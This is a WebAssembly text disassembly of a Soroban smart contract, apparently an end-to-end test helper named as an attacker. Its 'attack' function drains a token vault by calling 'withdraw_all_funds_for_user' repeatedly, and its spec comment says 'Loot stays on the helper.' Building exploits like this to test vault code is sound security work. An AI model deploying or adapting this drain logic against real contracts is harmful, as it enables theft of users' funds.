(module $odr_e2e_stellar_attacker.wasm
  (type (;0;) (func (param i64) (result i64)))
  (type (;1;) (func (result i64)))
  (type (;2;) (func (param i64 i64) (result i64)))
  (type (;3;) (func (param i64 i64 i64) (result i64)))
  (type (;4;) (func (param i32 i64 i64)))
  (type (;5;) (func (param i32 i32) (result i64)))
  (type (;6;) (func (param i32 i64 i64 i64)))
  (type (;7;) (func (param i64 i64 i64 i64) (result i64)))
  (type (;8;) (func (param i32 i64)))
  (type (;9;) (func (param i32 i32 i32)))
  (type (;10;) (func (param i32 i32 i32 i32) (result i64)))
  (type (;11;) (func (param i64 i64 i64)))
  (type (;12;) (func))
  (import "a" "0" (func $_ZN17soroban_env_guest5guest7address12require_auth17hcb77084d1bd29155E (;0;) (type 0)))
  (import "x" "7" (func $_ZN17soroban_env_guest5guest7context28get_current_contract_address17he4160c0746444edeE (;1;) (type 1)))
  (import "v" "_" (func $_ZN17soroban_env_guest5guest3vec7vec_new17h235bf8a9eb6c65c6E (;2;) (type 1)))
  (import "a" "3" (func $_ZN17soroban_env_guest5guest7address26authorize_as_curr_contract17he947fc921e518348E (;3;) (type 0)))
  (import "l" "8" (func $_ZN17soroban_env_guest5guest6ledger45extend_current_contract_instance_and_code_ttl17h78fdfe012db4b343E (;4;) (type 2)))
  (import "m" "9" (func $_ZN17soroban_env_guest5guest3map26map_new_from_linear_memory17h5b5b067bf4bb3d68E (;5;) (type 3)))
  (import "v" "g" (func $_ZN17soroban_env_guest5guest3vec26vec_new_from_linear_memory17hfdd8533d745f886eE (;6;) (type 2)))
  (import "i" "8" (func $_ZN17soroban_env_guest5guest3int16obj_to_i128_hi6417h3fce98f6ede88429E (;7;) (type 0)))
  (import "i" "7" (func $_ZN17soroban_env_guest5guest3int16obj_to_i128_lo6417h21838b2fb97c2840E (;8;) (type 0)))
  (import "b" "j" (func $_ZN17soroban_env_guest5guest3buf29symbol_new_from_linear_memory17ha1378c72b8e3a7a7E (;9;) (type 2)))
  (import "i" "6" (func $_ZN17soroban_env_guest5guest3int20obj_from_i128_pieces17h291138e8bc043c63E (;10;) (type 2)))
  (import "d" "_" (func $_ZN17soroban_env_guest5guest4call4call17h4418a19d0c0d181fE (;11;) (type 3)))
  (memory (;0;) 17)
  (global $__stack_pointer (;0;) (mut i32) i32.const 1048576)
  (global (;1;) i32 i32.const 1048704)
  (global (;2;) i32 i32.const 1048704)
  (export "memory" (memory 0))
  (export "ping" (func $ping))
  (export "attack" (func $attack))
  (export "_" (func $_))
  (export "__data_end" (global 1))
  (export "__heap_base" (global 2))
  (func $_ZN24odr_e2e_stellar_attacker11VaultClient9credit_of17hc2224e33de5abdb8E (;12;) (type 4) (param i32 i64 i64)
    (local i32 i64 i32)
    global.get $__stack_pointer
    i32.const 16
    i32.sub
    local.tee 3
    global.set $__stack_pointer
    local.get 3
    local.get 2
    i64.store
    i64.const 2
    local.set 4
    i32.const 1
    local.set 5
    block ;; label = @1
      loop ;; label = @2
        local.get 5
        i32.eqz
        br_if 1 (;@1;)
        local.get 5
        i32.const -1
        i32.add
        local.set 5
        local.get 2
        local.set 4
        br 0 (;@2;)
      end
    end
    local.get 3
    local.get 4
    i64.store offset=8
    local.get 0
    local.get 1
    i64.const 2944978599597124366
    local.get 3
    i32.const 8
    i32.add
    i32.const 1
    call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$18vec_new_from_slice17hc304bc34919657f3E
    call $_ZN11soroban_sdk3env3Env15invoke_contract17h9dd0d2567c3500a5E
    local.get 3
    i32.const 16
    i32.add
    global.set $__stack_pointer
  )
  (func $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$18vec_new_from_slice17hc304bc34919657f3E (;13;) (type 5) (param i32 i32) (result i64)
    local.get 0
    i64.extend_i32_u
    i64.const 32
    i64.shl
    i64.const 4
    i64.or
    local.get 1
    i64.extend_i32_u
    i64.const 32
    i64.shl
    i64.const 4
    i64.or
    call $_ZN17soroban_env_guest5guest3vec26vec_new_from_linear_memory17hfdd8533d745f886eE
  )
  (func $_ZN11soroban_sdk3env3Env15invoke_contract17h9dd0d2567c3500a5E (;14;) (type 6) (param i32 i64 i64 i64)
    (local i32)
    global.get $__stack_pointer
    i32.const 32
    i32.sub
    local.tee 4
    global.set $__stack_pointer
    local.get 4
    local.get 1
    local.get 2
    local.get 3
    call $_ZN17soroban_env_guest5guest4call4call17h4418a19d0c0d181fE
    call $_ZN104_$LT$i128$u20$as$u20$soroban_env_common..convert..TryFromVal$LT$E$C$soroban_env_common..val..Val$GT$$GT$12try_from_val17hce33f5e09a1314d7E
    block ;; label = @1
      local.get 4
      i32.load
      i32.const 1
      i32.ne
      br_if 0 (;@1;)
      call $_ZN4core6result13unwrap_failed17he2f060e878986789E
      unreachable
    end
    local.get 4
    i64.load offset=16
    local.set 3
    local.get 0
    local.get 4
    i64.load offset=24
    i64.store offset=8
    local.get 0
    local.get 3
    i64.store
    local.get 4
    i32.const 32
    i32.add
    global.set $__stack_pointer
  )
  (func $ping (;15;) (type 1) (result i64)
    i64.const 2
  )
  (func $attack (;16;) (type 7) (param i64 i64 i64 i64) (result i64)
    (local i32 i64 i64 i64 i64 i64 i32 i32 i32 i64 i64)
    global.get $__stack_pointer
    i32.const 112
    i32.sub
    local.tee 4
    global.set $__stack_pointer
    block ;; label = @1
      block ;; label = @2
        block ;; label = @3
          block ;; label = @4
            local.get 0
            i64.const 255
            i64.and
            i64.const 77
            i64.ne
            br_if 0 (;@4;)
            local.get 1
            i64.const 255
            i64.and
            i64.const 77
            i64.ne
            br_if 0 (;@4;)
            local.get 2
            i64.const 255
            i64.and
            i64.const 77
            i64.ne
            br_if 0 (;@4;)
            local.get 4
            i32.const 16
            i32.add
            local.get 3
            call $_ZN104_$LT$i128$u20$as$u20$soroban_env_common..convert..TryFromVal$LT$E$C$soroban_env_common..val..Val$GT$$GT$12try_from_val17hce33f5e09a1314d7E
            local.get 4
            i32.load offset=16
            i32.const 1
            i32.eq
            br_if 0 (;@4;)
            local.get 4
            i64.load offset=32
            local.set 5
            local.get 4
            i64.load offset=40
            local.set 6
            local.get 0
            call $_ZN17soroban_env_guest5guest7address12require_auth17hcb77084d1bd29155E
            drop
            local.get 5
            i64.eqz
            local.get 6
            i64.const 0
            i64.lt_s
            local.get 6
            i64.eqz
            select
            br_if 3 (;@1;)
            local.get 4
            i32.const 16
            i32.add
            local.get 1
            call $_ZN17soroban_env_guest5guest7context28get_current_contract_address17he4160c0746444edeE
            local.tee 3
            call $_ZN24odr_e2e_stellar_attacker11VaultClient9credit_of17hc2224e33de5abdb8E
            block ;; label = @5
              local.get 4
              i64.load offset=16
              local.get 4
              i64.load offset=24
              i64.or
              i64.eqz
              br_if 0 (;@5;)
              local.get 6
              local.set 7
              br 2 (;@3;)
            end
            local.get 4
            local.get 2
            local.get 3
            call $_ZN11soroban_sdk5token11TokenClient7balance17hde1f267ac2171ca7E
            local.get 4
            i64.load
            local.tee 8
            i64.eqz
            local.get 4
            i64.load offset=8
            local.tee 9
            i64.const 0
            i64.lt_s
            local.get 9
            i64.eqz
            select
            br_if 3 (;@1;)
            local.get 4
            i32.const 56
            i32.add
            local.set 10
            i32.const 1048611
            i32.const 8
            call $_ZN11soroban_sdk6symbol6Symbol3new17he3d4c01d12f36d64E
            local.set 0
            local.get 4
            local.get 8
            local.get 9
            call $_ZN60_$LT$U$u20$as$u20$soroban_sdk..env..IntoVal$LT$E$C$T$GT$$GT$8into_val17hb56d059988138dcbE
            i64.store offset=80
            local.get 4
            local.get 1
            i64.store offset=72
            local.get 4
            local.get 3
            i64.store offset=64
            i32.const 0
            local.set 11
            loop ;; label = @5
              block ;; label = @6
                local.get 11
                i32.const 24
                i32.ne
                br_if 0 (;@6;)
                i32.const 0
                local.set 11
                block ;; label = @7
                  loop ;; label = @8
                    local.get 11
                    i32.const 24
                    i32.eq
                    br_if 1 (;@7;)
                    local.get 4
                    i32.const 88
                    i32.add
                    local.get 11
                    i32.add
                    local.get 4
                    i32.const 64
                    i32.add
                    local.get 11
                    i32.add
                    i64.load
                    i64.store
                    local.get 11
                    i32.const 8
                    i32.add
                    local.set 11
                    br 0 (;@8;)
                  end
                end
                local.get 4
                i32.const 88
                i32.add
                i32.const 3
                call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$18vec_new_from_slice17hc304bc34919657f3E
                local.set 7
                local.get 4
                call $_ZN17soroban_env_guest5guest3vec7vec_new17h235bf8a9eb6c65c6E
                i64.store offset=48
                local.get 4
                local.get 7
                i64.store offset=40
                local.get 4
                local.get 0
                i64.store offset=32
                local.get 4
                local.get 2
                i64.store offset=24
                local.get 4
                i64.const 0
                i64.store offset=16
                local.get 4
                i64.const 2
                i64.store offset=56
                local.get 4
                i32.const 16
                i32.add
                local.set 11
                i32.const 1
                local.set 12
                block ;; label = @7
                  loop ;; label = @8
                    local.get 12
                    i32.const 1
                    i32.and
                    i32.eqz
                    br_if 1 (;@7;)
                    local.get 4
                    i32.const 88
                    i32.add
                    i32.const 1048576
                    i32.const 8
                    call $_ZN126_$LT$soroban_sdk..symbol..Symbol$u20$as$u20$soroban_env_common..convert..TryFromVal$LT$soroban_sdk..env..Env$C$$RF$str$GT$$GT$12try_from_val17hd6d0c563eb6c3bdeE
                    local.get 4
                    i32.load offset=88
                    br_if 4 (;@4;)
                    local.get 4
                    i64.load offset=96
                    local.set 0
                    local.get 4
                    local.get 11
                    i64.load offset=16
                    i64.store offset=104
                    local.get 4
                    local.get 11
                    i64.load offset=8
                    i64.store offset=96
                    local.get 4
                    local.get 11
                    i64.load offset=24
                    i64.store offset=88
                    local.get 4
                    i32.const 1048640
                    i32.const 3
                    local.get 4
                    i32.const 88
                    i32.add
                    i32.const 3
                    call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$19map_new_from_slices17h32c34993c6983996E
                    i64.store offset=64
                    local.get 4
                    local.get 11
                    i64.load offset=32
                    i64.store offset=72
                    local.get 4
                    i32.const 88
                    i32.add
                    local.get 0
                    i32.const 1048688
                    i32.const 2
                    local.get 4
                    i32.const 64
                    i32.add
                    i32.const 2
                    call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$19map_new_from_slices17h32c34993c6983996E
                    call $_ZN18soroban_env_common5tuple125_$LT$impl$u20$soroban_env_common..convert..TryFromVal$LT$E$C$$LP$T0$C$T1$RP$$GT$$u20$for$u20$soroban_env_common..val..Val$GT$12try_from_val17hbfd9e332a4003bd8E
                    local.get 4
                    i32.load offset=88
                    i32.const 1
                    i32.eq
                    br_if 4 (;@4;)
                    local.get 4
                    local.get 4
                    i64.load offset=96
                    i64.store offset=56
                    i32.const 0
                    local.set 12
                    local.get 10
                    local.set 11
                    br 0 (;@8;)
                  end
                end
                local.get 4
                i32.const 56
                i32.add
                i32.const 1
                call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$18vec_new_from_slice17hc304bc34919657f3E
                call $_ZN17soroban_env_guest5guest7address26authorize_as_curr_contract17he947fc921e518348E
                drop
                local.get 4
                local.get 8
                local.get 9
                call $_ZN60_$LT$U$u20$as$u20$soroban_sdk..env..IntoVal$LT$E$C$T$GT$$GT$8into_val17hb56d059988138dcbE
                i64.store offset=96
                local.get 4
                local.get 3
                i64.store offset=88
                i32.const 0
                local.set 11
                loop ;; label = @7
                  block ;; label = @8
                    local.get 11
                    i32.const 16
                    i32.ne
                    br_if 0 (;@8;)
                    i32.const 0
                    local.set 11
                    block ;; label = @9
                      loop ;; label = @10
                        local.get 11
                        i32.const 16
                        i32.eq
                        br_if 1 (;@9;)
                        local.get 4
                        i32.const 16
                        i32.add
                        local.get 11
                        i32.add
                        local.get 4
                        i32.const 88
                        i32.add
                        local.get 11
                        i32.add
                        i64.load
                        i64.store
                        local.get 11
                        i32.const 8
                        i32.add
                        local.set 11
                        br 0 (;@10;)
                      end
                    end
                    local.get 1
                    i64.const 733055682328846
                    local.get 4
                    i32.const 16
                    i32.add
                    i32.const 2
                    call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$18vec_new_from_slice17hc304bc34919657f3E
                    call $_ZN11soroban_sdk3env3Env15invoke_contract17h375f13cfa8df9643E
                    local.get 9
                    local.get 6
                    i64.xor
                    i64.const -1
                    i64.xor
                    local.get 9
                    local.get 9
                    local.get 6
                    i64.add
                    local.get 8
                    local.get 5
                    i64.add
                    local.tee 5
                    local.get 8
                    i64.lt_u
                    i64.extend_i32_u
                    i64.add
                    local.tee 7
                    i64.xor
                    i64.and
                    i64.const 0
                    i64.lt_s
                    br_if 6 (;@2;)
                    br 5 (;@3;)
                  end
                  local.get 4
                  i32.const 16
                  i32.add
                  local.get 11
                  i32.add
                  i64.const 2
                  i64.store
                  local.get 11
                  i32.const 8
                  i32.add
                  local.set 11
                  br 0 (;@7;)
                end
              end
              local.get 4
              i32.const 88
              i32.add
              local.get 11
              i32.add
              i64.const 2
              i64.store
              local.get 11
              i32.const 8
              i32.add
              local.set 11
              br 0 (;@5;)
            end
          end
          unreachable
        end
        local.get 4
        i32.const 16
        i32.add
        local.get 1
        local.get 3
        call $_ZN24odr_e2e_stellar_attacker11VaultClient9credit_of17hc2224e33de5abdb8E
        local.get 4
        i64.load offset=24
        local.set 9
        local.get 4
        i64.load offset=16
        local.set 13
        i32.const 0
        local.set 12
        i64.const 0
        local.set 8
        i64.const 0
        local.set 6
        block ;; label = @3
          loop ;; label = @4
            local.get 12
            i32.const 15
            i32.gt_u
            br_if 1 (;@3;)
            local.get 8
            local.get 5
            i64.ge_u
            local.get 6
            local.get 7
            i64.ge_s
            local.get 6
            local.get 7
            i64.eq
            select
            br_if 1 (;@3;)
            local.get 4
            i32.const 16
            i32.add
            local.get 2
            local.get 1
            call $_ZN11soroban_sdk5token11TokenClient7balance17hde1f267ac2171ca7E
            local.get 4
            i64.load offset=16
            local.get 13
            i64.lt_u
            local.get 4
            i64.load offset=24
            local.tee 0
            local.get 9
            i64.lt_s
            local.get 0
            local.get 9
            i64.eq
            select
            br_if 1 (;@3;)
            local.get 12
            local.get 12
            i32.const 16
            i32.lt_u
            i32.add
            local.set 12
            i32.const 1048584
            i32.const 27
            call $_ZN11soroban_sdk6symbol6Symbol3new17he3d4c01d12f36d64E
            local.set 14
            local.get 4
            local.get 3
            i64.store offset=88
            i64.const 2
            local.set 0
            i32.const 1
            local.set 11
            block ;; label = @5
              loop ;; label = @6
                local.get 11
                i32.eqz
                br_if 1 (;@5;)
                local.get 11
                i32.const -1
                i32.add
                local.set 11
                local.get 3
                local.set 0
                br 0 (;@6;)
              end
            end
            local.get 4
            local.get 0
            i64.store offset=16
            local.get 1
            local.get 14
            local.get 4
            i32.const 16
            i32.add
            i32.const 1
            call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$18vec_new_from_slice17hc304bc34919657f3E
            call $_ZN11soroban_sdk3env3Env15invoke_contract17h375f13cfa8df9643E
            local.get 6
            local.get 9
            i64.xor
            i64.const -1
            i64.xor
            local.get 6
            local.get 6
            local.get 9
            i64.add
            local.get 8
            local.get 13
            i64.add
            local.tee 0
            local.get 8
            i64.lt_u
            i64.extend_i32_u
            i64.add
            local.tee 14
            i64.xor
            i64.and
            i64.const 0
            i64.lt_s
            br_if 2 (;@2;)
            local.get 0
            local.set 8
            local.get 14
            local.set 6
            br 0 (;@4;)
          end
        end
        i64.const 429496729600004
        i64.const 429496729600004
        call $_ZN17soroban_env_guest5guest6ledger45extend_current_contract_instance_and_code_ttl17h78fdfe012db4b343E
        drop
        local.get 4
        i32.const 112
        i32.add
        global.set $__stack_pointer
        i64.const 2
        return
      end
      call $_ZN4core6result13unwrap_failed17he2f060e878986789E
      unreachable
    end
    call $_ZN4core9panicking9panic_fmt17hd534225921b41838E
    unreachable
  )
  (func $_ZN104_$LT$i128$u20$as$u20$soroban_env_common..convert..TryFromVal$LT$E$C$soroban_env_common..val..Val$GT$$GT$12try_from_val17hce33f5e09a1314d7E (;17;) (type 8) (param i32 i64)
    (local i32 i64)
    block ;; label = @1
      block ;; label = @2
        block ;; label = @3
          block ;; label = @4
            local.get 1
            i32.wrap_i64
            i32.const 255
            i32.and
            local.tee 2
            i32.const 69
            i32.eq
            br_if 0 (;@4;)
            local.get 2
            i32.const 11
            i32.ne
            br_if 2 (;@2;)
            local.get 0
            local.get 1
            i64.const 63
            i64.shr_s
            i64.store offset=24
            local.get 0
            local.get 1
            i64.const 8
            i64.shr_s
            i64.store offset=16
            br 1 (;@3;)
          end
          local.get 1
          call $_ZN17soroban_env_guest5guest3int16obj_to_i128_hi6417h3fce98f6ede88429E
          local.set 3
          local.get 1
          call $_ZN17soroban_env_guest5guest3int16obj_to_i128_lo6417h21838b2fb97c2840E
          local.set 1
          local.get 0
          local.get 3
          i64.store offset=24
          local.get 0
          local.get 1
          i64.store offset=16
        end
        i64.const 0
        local.set 1
        br 1 (;@1;)
      end
      local.get 0
      i64.const 34359740419
      i64.store offset=8
      i64.const 1
      local.set 1
    end
    local.get 0
    local.get 1
    i64.store
  )
  (func $_ZN11soroban_sdk5token11TokenClient7balance17hde1f267ac2171ca7E (;18;) (type 4) (param i32 i64 i64)
    (local i32)
    global.get $__stack_pointer
    i32.const 16
    i32.sub
    local.tee 3
    global.set $__stack_pointer
    local.get 3
    local.get 2
    i64.store offset=8
    local.get 0
    local.get 1
    i64.const 696753673873934
    local.get 3
    i32.const 8
    i32.add
    i32.const 1
    call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$18vec_new_from_slice17hc304bc34919657f3E
    call $_ZN11soroban_sdk3env3Env15invoke_contract17h9dd0d2567c3500a5E
    local.get 3
    i32.const 16
    i32.add
    global.set $__stack_pointer
  )
  (func $_ZN11soroban_sdk6symbol6Symbol3new17he3d4c01d12f36d64E (;19;) (type 5) (param i32 i32) (result i64)
    (local i32 i64)
    global.get $__stack_pointer
    i32.const 16
    i32.sub
    local.tee 2
    global.set $__stack_pointer
    local.get 2
    local.get 0
    local.get 1
    call $_ZN113_$LT$soroban_env_common..symbol..Symbol$u20$as$u20$soroban_env_common..convert..TryFromVal$LT$E$C$$RF$str$GT$$GT$12try_from_val17h431aed610830f278E
    block ;; label = @1
      local.get 2
      i32.load
      i32.const 1
      i32.ne
      br_if 0 (;@1;)
      unreachable
    end
    local.get 2
    i64.load offset=8
    local.set 3
    local.get 2
    i32.const 16
    i32.add
    global.set $__stack_pointer
    local.get 3
  )
  (func $_ZN60_$LT$U$u20$as$u20$soroban_sdk..env..IntoVal$LT$E$C$T$GT$$GT$8into_val17hb56d059988138dcbE (;20;) (type 2) (param i64 i64) (result i64)
    block ;; label = @1
      local.get 0
      i64.const 36028797018963968
      i64.add
      i64.const 72057594037927935
      i64.gt_u
      br_if 0 (;@1;)
      local.get 0
      local.get 0
      i64.xor
      local.get 1
      local.get 0
      i64.const 63
      i64.shr_s
      i64.xor
      i64.or
      i64.const 0
      i64.ne
      br_if 0 (;@1;)
      local.get 0
      i64.const 8
      i64.shl
      i64.const 11
      i64.or
      return
    end
    local.get 1
    local.get 0
    call $_ZN17soroban_env_guest5guest3int20obj_from_i128_pieces17h291138e8bc043c63E
  )
  (func $_ZN126_$LT$soroban_sdk..symbol..Symbol$u20$as$u20$soroban_env_common..convert..TryFromVal$LT$soroban_sdk..env..Env$C$$RF$str$GT$$GT$12try_from_val17hd6d0c563eb6c3bdeE (;21;) (type 9) (param i32 i32 i32)
    (local i32 i64)
    global.get $__stack_pointer
    i32.const 16
    i32.sub
    local.tee 3
    global.set $__stack_pointer
    local.get 3
    local.get 1
    local.get 2
    call $_ZN113_$LT$soroban_env_common..symbol..Symbol$u20$as$u20$soroban_env_common..convert..TryFromVal$LT$E$C$$RF$str$GT$$GT$12try_from_val17h431aed610830f278E
    i64.const 1
    local.set 4
    block ;; label = @1
      local.get 3
      i32.load
      br_if 0 (;@1;)
      local.get 0
      local.get 3
      i64.load offset=8
      i64.store offset=8
      i64.const 0
      local.set 4
    end
    local.get 0
    local.get 4
    i64.store
    local.get 3
    i32.const 16
    i32.add
    global.set $__stack_pointer
  )
  (func $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$19map_new_from_slices17h32c34993c6983996E (;22;) (type 10) (param i32 i32 i32 i32) (result i64)
    block ;; label = @1
      local.get 1
      local.get 3
      i32.eq
      br_if 0 (;@1;)
      unreachable
    end
    local.get 0
    i64.extend_i32_u
    i64.const 32
    i64.shl
    i64.const 4
    i64.or
    local.get 2
    i64.extend_i32_u
    i64.const 32
    i64.shl
    i64.const 4
    i64.or
    local.get 1
    i64.extend_i32_u
    i64.const 32
    i64.shl
    i64.const 4
    i64.or
    call $_ZN17soroban_env_guest5guest3map26map_new_from_linear_memory17h5b5b067bf4bb3d68E
  )
  (func $_ZN18soroban_env_common5tuple125_$LT$impl$u20$soroban_env_common..convert..TryFromVal$LT$E$C$$LP$T0$C$T1$RP$$GT$$u20$for$u20$soroban_env_common..val..Val$GT$12try_from_val17hbfd9e332a4003bd8E (;23;) (type 4) (param i32 i64 i64)
    (local i32)
    global.get $__stack_pointer
    i32.const 16
    i32.sub
    local.tee 3
    global.set $__stack_pointer
    local.get 3
    local.get 2
    i64.store offset=8
    local.get 3
    local.get 1
    i64.store
    local.get 3
    i32.const 2
    call $_ZN84_$LT$soroban_env_guest..guest..Guest$u20$as$u20$soroban_env_common..env..EnvBase$GT$18vec_new_from_slice17hc304bc34919657f3E
    local.set 2
    local.get 0
    i64.const 0
    i64.store
    local.get 0
    local.get 2
    i64.store offset=8
    local.get 3
    i32.const 16
    i32.add
    global.set $__stack_pointer
  )
  (func $_ZN11soroban_sdk3env3Env15invoke_contract17h375f13cfa8df9643E (;24;) (type 11) (param i64 i64 i64)
    block ;; label = @1
      local.get 0
      local.get 1
      local.get 2
      call $_ZN17soroban_env_guest5guest4call4call17h4418a19d0c0d181fE
      i64.const 255
      i64.and
      i64.const 2
      i64.eq
      br_if 0 (;@1;)
      call $_ZN4core6result13unwrap_failed17he2f060e878986789E
      unreachable
    end
  )
  (func $_ZN4core6result13unwrap_failed17he2f060e878986789E (;25;) (type 12)
    call $_ZN4core9panicking9panic_fmt17hd534225921b41838E
    unreachable
  )
  (func $_ZN4core9panicking9panic_fmt17hd534225921b41838E (;26;) (type 12)
    unreachable
  )
  (func $_ZN113_$LT$soroban_env_common..symbol..Symbol$u20$as$u20$soroban_env_common..convert..TryFromVal$LT$E$C$$RF$str$GT$$GT$12try_from_val17h431aed610830f278E (;27;) (type 9) (param i32 i32 i32)
    (local i64 i32 i32 i32 i32)
    block ;; label = @1
      block ;; label = @2
        local.get 2
        i32.const 9
        i32.gt_u
        br_if 0 (;@2;)
        i64.const 0
        local.set 3
        local.get 2
        local.set 4
        local.get 1
        local.set 5
        loop ;; label = @3
          block ;; label = @4
            local.get 4
            br_if 0 (;@4;)
            local.get 3
            i64.const 8
            i64.shl
            i64.const 14
            i64.or
            local.set 3
            br 3 (;@1;)
          end
          i32.const 1
          local.set 6
          block ;; label = @4
            local.get 5
            i32.load8_u
            local.tee 7
            i32.const 95
            i32.eq
            br_if 0 (;@4;)
            block ;; label = @5
              local.get 7
              i32.const -48
              i32.add
              i32.const 255
              i32.and
              i32.const 10
              i32.lt_u
              br_if 0 (;@5;)
              block ;; label = @6
                local.get 7
                i32.const -65
                i32.add
                i32.const 255
                i32.and
                i32.const 26
                i32.lt_u
                br_if 0 (;@6;)
                local.get 7
                i32.const -97
                i32.add
                i32.const 255
                i32.and
                i32.const 25
                i32.gt_u
                br_if 4 (;@2;)
                local.get 7
                i32.const -59
                i32.add
                local.set 6
                br 2 (;@4;)
              end
              local.get 7
              i32.const -53
              i32.add
              local.set 6
              br 1 (;@4;)
            end
            local.get 7
            i32.const -46
            i32.add
            local.set 6
          end
          local.get 3
          i64.const 6
          i64.shl
          local.get 6
          i64.extend_i32_u
          i64.const 255
          i64.and
          i64.or
          local.set 3
          local.get 4
          i32.const -1
          i32.add
          local.set 4
          local.get 5
          i32.const 1
          i32.add
          local.set 5
          br 0 (;@3;)
        end
      end
      local.get 1
      i64.extend_i32_u
      i64.const 32
      i64.shl
      i64.const 4
      i64.or
      local.get 2
      i64.extend_i32_u
      i64.const 32
      i64.shl
      i64.const 4
      i64.or
      call $_ZN17soroban_env_guest5guest3buf29symbol_new_from_linear_memory17ha1378c72b8e3a7a7E
      local.set 3
    end
    local.get 0
    i64.const 0
    i64.store
    local.get 0
    local.get 3
    i64.store offset=8
  )
  (func $_ (;28;) (type 12))
  (data $.rodata (;0;) (i32.const 1048576) "Contractwithdraw_all_funds_for_usertransferargscontractfn_name\00\00+\00\10\00\04\00\00\00/\00\10\00\08\00\00\007\00\10\00\07\00\00\00contextsub_invocations\00\00X\00\10\00\07\00\00\00_\00\10\00\0f\00\00\00")
  (@custom "contractspecv0" (after data) "\00\00\00\00\00\00\00\00\00\00\00\04ping\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00m`token` is the vault's SAC. The helper's own SAC balance is the seed.\0aLoot stays on the helper, as on Solana.\00\00\00\00\00\00\06attack\00\00\00\00\00\04\00\00\00\00\00\00\00\08attacker\00\00\00\13\00\00\00\00\00\00\00\05vault\00\00\00\00\00\00\13\00\00\00\00\00\00\00\05token\00\00\00\00\00\00\13\00\00\00\00\00\00\00\05steal\00\00\00\00\00\00\0b\00\00\00\00")
  (@custom "contractenvmetav0" (after data) "\00\00\00\00\00\00\00\16\00\00\00\00")
  (@custom "contractmetav0" (after data) "\00\00\00\00\00\00\00\05rsver\00\00\00\00\00\00\061.88.0\00\00\00\00\00\00\00\00\00\08rssdkver\00\00\00022.0.11#34f7f53ae31e0fd02aab436a9872e79fa671ca02")
  (@producers
    (language "Rust" "")
    (processed-by "rustc" "1.88.0 (6b00bc388 2025-06-23)")
  )
  (@custom "target_features" (after data) "\01+\0fmutable-globals")
)
